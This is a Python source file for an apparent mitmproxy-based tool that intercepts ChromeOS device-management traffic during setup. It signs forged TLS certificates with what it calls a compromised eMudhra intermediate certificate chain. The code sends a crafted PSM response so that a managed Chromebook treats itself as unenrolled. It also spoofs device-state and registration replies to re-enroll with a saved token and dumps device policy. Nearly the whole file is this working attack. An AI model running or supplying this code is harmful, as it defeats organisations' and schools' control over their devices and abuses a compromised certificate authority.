import argparse
import asyncio
import logging
import sys
from pathlib import Path

from mitmproxy import http, tls
from mitmproxy.options import Options
from mitmproxy.tools.dump import DumpMaster

from google.protobuf.json_format import MessageToJson

from interfaces import chrome_device_policy_pb2 as cdp
from interfaces import device_management_backend_pb2 as dm

ROOT = Path(__file__).resolve().parent
PAYLOAD = ROOT / "payload" / "psm_response.bin"
DM_PATH = "/devicemanagement/"

log = logging.getLogger("emudhroll")

CA_MODES = {
    "default": "mitmproxy's own CA - ChromeOS will NOT trust it",
    "emudhra": "compromised eMudhra intermediate, emSign root path",
    "emudhra-old": "compromised eMudhra intermediate, Sectigo AAA cross-sign",
}


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Intercept ChromeOS device management traffic at OOBE.",
    )
    parser.add_argument("-e", "--enroll", action="store_true",
                        help="temporarily re-enroll the device with the saved dmtoken")
    parser.add_argument("-p", "--policy", action="store_true",
                        help="dump device policy to policy.json")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="enable mitmproxy verbose logging")
    parser.add_argument("-P", "--port", type=int, default=8080,
                        help="port for the proxy server to listen on")
    parser.add_argument("--ca", choices=sorted(CA_MODES), default="emudhra",
                        help="certificate chain used to sign forged certs (default: emudhra)")
    parser.add_argument("--allow-host", default="m.google.com",
                        help="host that gets intercepted; everything else is tunneled untouched")
    parser.add_argument("--dump", metavar="DIR",
                        help="write every intercepted request to DIR for inspection")
    parser.add_argument("--no-intro", action="store_true",
                        help="skip the launch animation")
    return parser.parse_args()


def setup_logging(verbose: bool) -> None:
    logging.basicConfig(
        level=logging.DEBUG if verbose else logging.INFO,
        format="[%(levelname)s] %(message)s",
        stream=sys.stdout,
        force=True,
    )
    logging.getLogger("mitmproxy").setLevel(logging.DEBUG if verbose else logging.WARNING)


def summarize(body: bytes) -> str:
    """Compact description of a DeviceManagementResponse, for the log."""
    if not body:
        return "empty body"

    response = dm.DeviceManagementResponse()
    try:
        response.ParseFromString(body)
    except Exception:
        return f"unparsed body ({len(body)} B)"

    fields = [field.name for field, _ in response.ListFields()]
    if not fields:
        return "empty message"

    parts = []
    if response.error_message:
        parts.append(f"error={response.error_message!r}")
    if response.error_detail:
        parts.append(f"detail={response.error_detail}")

    if response.HasField("register_response"):
        reg = response.register_response
        mode = dm.DeviceRegisterResponse.DeviceMode.Name(reg.enrollment_type)
        parts.append(
            f"register: mode={mode} "
            f"token={'yes' if reg.device_management_token else 'no'}"
        )
    if response.HasField("policy_response"):
        parts.append(f"policy: {len(response.policy_response.responses)} entries")
    if response.HasField("device_initial_enrollment_state_response"):
        parts.append("initial_enrollment_state_response")

    parts.append("set=" + ",".join(fields))
    return " | ".join(parts)


def describe_ca(mode: str) -> str:
    if mode == "default":
        return CA_MODES[mode]
    try:
        from cryptography import x509
        from mitmproxy import certs as mc

        chain = x509.load_pem_x509_certificates(mc.EMUDHRA_CHAIN_PEM)
        return f"{chain[0].subject.rfc4514_string()} ({CA_MODES[mode]})"
    except Exception as exc:  # pragma: no cover - fork dependent
        return f"{mode} (could not inspect chain: {exc})"


class DMProxy:
    def __init__(self, master: DumpMaster, args: argparse.Namespace) -> None:
        self.master = master
        self.args = args
        self.enroll = args.enroll
        self.policy = args.policy
        self.dump_dir = Path(args.dump).expanduser().resolve() if args.dump else None

        if self.dump_dir:
            self.dump_dir.mkdir(parents=True, exist_ok=True)

        if self.enroll:
            token_file = ROOT / "dmtoken.txt"
            if token_file.exists():
                self.deviceid, self.dmtoken = token_file.read_text().strip().split(":", 1)
                log.info("loaded saved dmtoken for device %s", self.deviceid)
            else:
                self.deviceid = input("deviceid: ").strip()
                self.dmtoken = input("dmtoken: ").strip()
                token_file.write_text(f"{self.deviceid}:{self.dmtoken}")
                log.info("saved dmtoken to %s", token_file)

        if not self.enroll and not self.policy:
            self.psm_response = PAYLOAD.read_bytes()
            log.info("loaded PSM payload (%d bytes) from %s", len(self.psm_response), PAYLOAD)

    # -- hooks ---------------------------------------------------------------

    def tls_start_client(self, tls_start: tls.TlsData) -> None:
        sni = getattr(tls_start.conn, "sni", None)
        log.debug("TLS handshake from client, SNI=%s", sni)

    def request(self, flow: http.HTTPFlow) -> None:
        if DM_PATH not in flow.request.path:
            return

        req_type = flow.request.query.get("request")
        log.info("-> %s %s (request=%s)", flow.request.method, flow.request.path, req_type)

        if self.dump_dir:
            self._dump(flow, "req", flow.request.content or b"")

        if self.policy:
            return

        if not self.enroll and req_type == "enterprise_psm_check":
            self._respond(flow, self.psm_response)
            log.info("sent crafted PSM response (device should compute 'not a member')")
            return

        if self.enroll and req_type == "device_state_retrieval":
            response = dm.DeviceManagementResponse()
            response.device_state_retrieval_response.restore_mode = 4
            self._respond(flow, response.SerializeToString())
            log.info("spoofed device_state_retrieval (restore_mode=4)")
            return

        if self.enroll and req_type == "certificate_based_register":
            data = dm.DeviceManagementResponse()
            data.register_response.device_management_token = self.dmtoken
            data.register_response.enrollment_type = dm.DeviceRegisterResponse.ENTERPRISE
            self._respond(flow, data.SerializeToString())
            log.info("spoofed certificate_based_register with saved dmtoken")
            return

        if self.enroll:
            flow.request.query["deviceid"] = self.deviceid
            log.debug("rewrote deviceid=%s", self.deviceid)

    def response(self, flow: http.HTTPFlow) -> None:
        if DM_PATH not in flow.request.path:
            return

        req_type = flow.request.query.get("request")
        body = flow.response.content or b""
        log.info("<- %s %s :: %s", flow.response.status_code, req_type, summarize(body))

        if self.dump_dir:
            self._dump(flow, "resp", body)

        if self.policy:
            self._maybe_write_policy(flow, req_type)

    def _maybe_write_policy(self, flow: http.HTTPFlow, req_type: str | None) -> None:
        if req_type != "policy" or flow.response.status_code != 200:
            return

        request = dm.DeviceManagementRequest()
        request.ParseFromString(flow.request.content)

        if request.policy_request.reason != dm.DevicePolicyRequest.BROWSER_START:
            return

        response = dm.DeviceManagementResponse()
        response.ParseFromString(flow.response.content)

        policy_data = dm.PolicyData()
        policy_data.ParseFromString(response.policy_response.responses[0].policy_data)

        settings = cdp.ChromeDeviceSettingsProto()
        settings.ParseFromString(policy_data.policy_value)

        policy_file = ROOT / "policy.json"
        policy_file.write_text(MessageToJson(settings))

        log.info("wrote device policy out to %s", policy_file)
        self.master.shutdown()

    def error(self, flow: http.HTTPFlow) -> None:
        if DM_PATH not in flow.request.path:
            return

        message = flow.error.msg if flow.error else "unknown error"
        log.warning("!! connection failed on %s: %s", flow.request.path, message)

        if "tls" in message.lower() or "certificate" in message.lower():
            log.warning(
                "!! the client refused our certificate. This is a trust/revocation "
                "problem on the Chromebook side, not a payload problem: try "
                "--ca emudhra-old, or accept that the chain is revoked on this build."
            )

    # -- helpers -------------------------------------------------------------

    @staticmethod
    def _respond(flow: http.HTTPFlow, body: bytes) -> None:
        flow.response = http.Response.make(
            200, body, {"Content-Type": "application/x-protobuffer"},
        )

    def _dump(self, flow: http.HTTPFlow, kind: str, payload: bytes) -> None:
        assert self.dump_dir is not None
        name = flow.request.query.get("request") or "unknown"
        base = self.dump_dir / f"{flow.id}-{name}"

        try:
            (self.dump_dir / f"{flow.id}-{name}.{kind}.bin").write_bytes(payload)
            if kind == "req":
                headers = "\n".join(f"{k}: {v}" for k, v in flow.request.headers.items())
                (self.dump_dir / f"{flow.id}-{name}.{kind}.txt").write_text(
                    f"{flow.request.method} {flow.request.pretty_url}\n\n{headers}\n"
                )
            log.debug("dumped %s to %s.*", kind, base)
        except OSError as exc:
            log.warning("could not dump %s: %s", kind, exc)


async def main(args: argparse.Namespace) -> None:
    setup_logging(args.verbose)

    opts = Options(listen_port=args.port, allow_hosts=[args.allow_host])
    master = DumpMaster(opts, with_termlog=args.verbose, with_dumper=args.verbose)

    if args.ca != "default":
        try:
            opts.update(
                emudhra=args.ca in ("emudhra", "emudhra-old"),
                emudhra_old=args.ca == "emudhra-old",
            )
        except KeyError:
            log.error(
                "this mitmproxy build has no --emudhra option. The stock package "
                "cannot mint eMudhra certificates; install the patched build."
            )
            return

    master.addons.add(DMProxy(master, args))

    log.info("signing with: %s", describe_ca(args.ca))
    log.info("intercepting: %s", args.allow_host)
    log.info("listening at *:%d", args.port)

    await master.run()


if __name__ == "__main__":
    args = parse_args()
    try:
        if not args.no_intro:
            try:
                from intro import play

                play()
            except Exception:  # a cosmetic splash must never block the tool
                pass
        asyncio.run(main(args))
    except KeyboardInterrupt:
        pass
